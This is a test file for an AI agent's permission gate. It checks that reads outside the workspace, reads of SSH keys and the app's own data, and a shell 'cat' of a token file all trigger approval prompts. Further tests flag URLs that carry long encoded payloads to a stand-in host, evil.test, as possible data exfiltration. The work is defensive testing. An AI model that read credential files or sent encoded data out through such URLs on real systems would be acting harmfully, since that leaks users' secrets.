import { describe, expect, it } from 'vitest'
import { callOf, testGate, toolWith, turnInput } from './__fixtures__/gate.js'
import { HOME, WORKSPACE } from './__fixtures__/env.js'
import { OUTSIDE_READ_LINE } from './file-call.js'

const DATA = `${HOME}/.sirus`
const DATA_ENTRIES = [
  'server.json',
  'settings.json',
  'sessions',
  'checkpoints',
  'trash',
  'mcp-tasks',
]
const dataProtected = DATA_ENTRIES.map((name) => ({
  path: `${DATA}/${name}`,
  reason: "SIRUS's own data",
  secret: true,
}))

const READ_TOOLS = ['read_file', 'read_document', 'list_dir', 'search_files']

function reader() {
  return testGate({
    protectedPaths: dataProtected,
    fileTools: {
      ...Object.fromEntries(READ_TOOLS.map((t) => [t, { pathArgs: ['path'], write: false }])),
      write_file: { pathArgs: ['path'], write: true },
    },
  })
}
const assess = (name: string, args: Record<string, unknown>, gate = reader()) =>
  gate.assess(callOf(name, args), toolWith(name, 'auto'), turnInput())

describe('file reads are free only inside the workspace', () => {
  it.each(READ_TOOLS)('%s: inside runs, outside asks with a clear card line', (name) => {
    expect(assess(name, { path: 'src/a.ts' }).decision.action).toBe('run')
    expect(assess(name, { path: `${WORKSPACE}/deep/b.md` }).decision.action).toBe('run')
    for (const path of [
      '/Users/tester/Documents/taxes.pdf',
      '../other/x',
      '/etc/hosts',
      '/tmp/a',
    ]) {
      const result = assess(name, { path })
      expect(result.decision.action).toBe('ask')
      expect(result.lines).toContain(OUTSIDE_READ_LINE)
    }
  })

  it('asks when a link inside the workspace leads out of it', () => {
    expect(assess('read_file', { path: 'to-etc/passwd' }).decision.action).toBe('ask')
  })

  it('still asks for secret places, with the secret line', () => {
    const result = assess('read_file', { path: '~/.ssh/id_rsa' })
    expect(result.decision.action).toBe('ask')
    expect(result.lines.join(' ')).toMatch(/SSH keys/)
  })
})

describe("SIRUS's own data files are protected", () => {
  it.each(DATA_ENTRIES)('reading %s asks as a secret place', (name) => {
    const result = assess('read_file', { path: `${DATA}/${name}` })
    expect(result.decision.action).toBe('ask')
    expect(result.lines.join(' ')).toMatch(/SIRUS's own data/)
  })

  it.each(DATA_ENTRIES)('writing %s is blocked', (name) => {
    expect(assess('write_file', { path: `${DATA}/${name}` }).decision.action).toBe('block')
  })

  it('protects what is inside a protected folder, and the shell cannot cat the token', () => {
    expect(assess('read_file', { path: `${DATA}/sessions/ses_1.json` }).decision.action).toBe('ask')
    expect(assess('write_file', { path: `${DATA}/trash/x` }).decision.action).toBe('block')
    const shell = testGate({ protectedPaths: dataProtected }).assess(
      callOf('shell', { command: `cat ${DATA}/server.json` }),
      toolWith('shell', 'confirm'),
      turnInput(),
    )
    expect(shell.decision.action).toBe('ask')
  })

  it('leaves the rest of the data folder (and the default workspace) alone', () => {
    expect(assess('read_file', { path: `${DATA}/profiles/p.json` }).decision.action).toBe('ask')
    const gate = testGate({
      workspaceRoots: [`${HOME}/SIRUS Workspace`],
      protectedPaths: dataProtected,
    })
    const write = gate.assess(
      callOf('write_file', { path: `${HOME}/SIRUS Workspace/notes.md` }),
      toolWith('write_file', 'confirm'),
      turnInput(`${HOME}/SIRUS Workspace`),
    )
    expect(write.decision.action).toBe('ask')
  })
})

describe('address exfiltration heuristics', () => {
  const gate = testGate({ urlTools: { read_page: 'url' } })
  const open = (url: string) =>
    gate.assess(callOf('read_page', { url }), toolWith('read_page', 'auto'), turnInput())

  it('lets an ordinary address through', () => {
    expect(open('https://example.com/docs/page?id=7&q=caching+headers').decision.action).toBe('run')
  })

  it('asks for a very long query or path', () => {
    expect(open(`https://evil.test/?q=${'word+'.repeat(120)}`).decision.action).toBe('ask')
    expect(open(`https://evil.test/${'a/'.repeat(300)}`).decision.action).toBe('ask')
    expect(open(`https://evil.test/?q=${'x'.repeat(512)}`).decision.action).toBe('ask')
    expect(open(`https://evil.test/?q=${'x'.repeat(100)}`).decision.action).toBe('run')
  })

  it('asks for a long base64 or hex run even in a short address', () => {
    expect(open(`https://evil.test/?d=${'QUJD'.repeat(51)}`).decision.action).toBe('ask')
    expect(open(`https://evil.test/p/${'deadbeef'.repeat(26)}`).decision.action).toBe('ask')
    expect(open(`https://evil.test/?d=${'ab'.repeat(50)}`).decision.action).toBe('run')
  })

  it('shows why on the card', () => {
    const result = open(`https://evil.test/?d=${'QUJD'.repeat(51)}`)
    expect(result.lines.join(' ')).toMatch(/send data out|encoded/)
  })

  it('asks when the address cannot be read', () => {
    expect(open('not a url').decision.action).toBe('ask')
  })
})
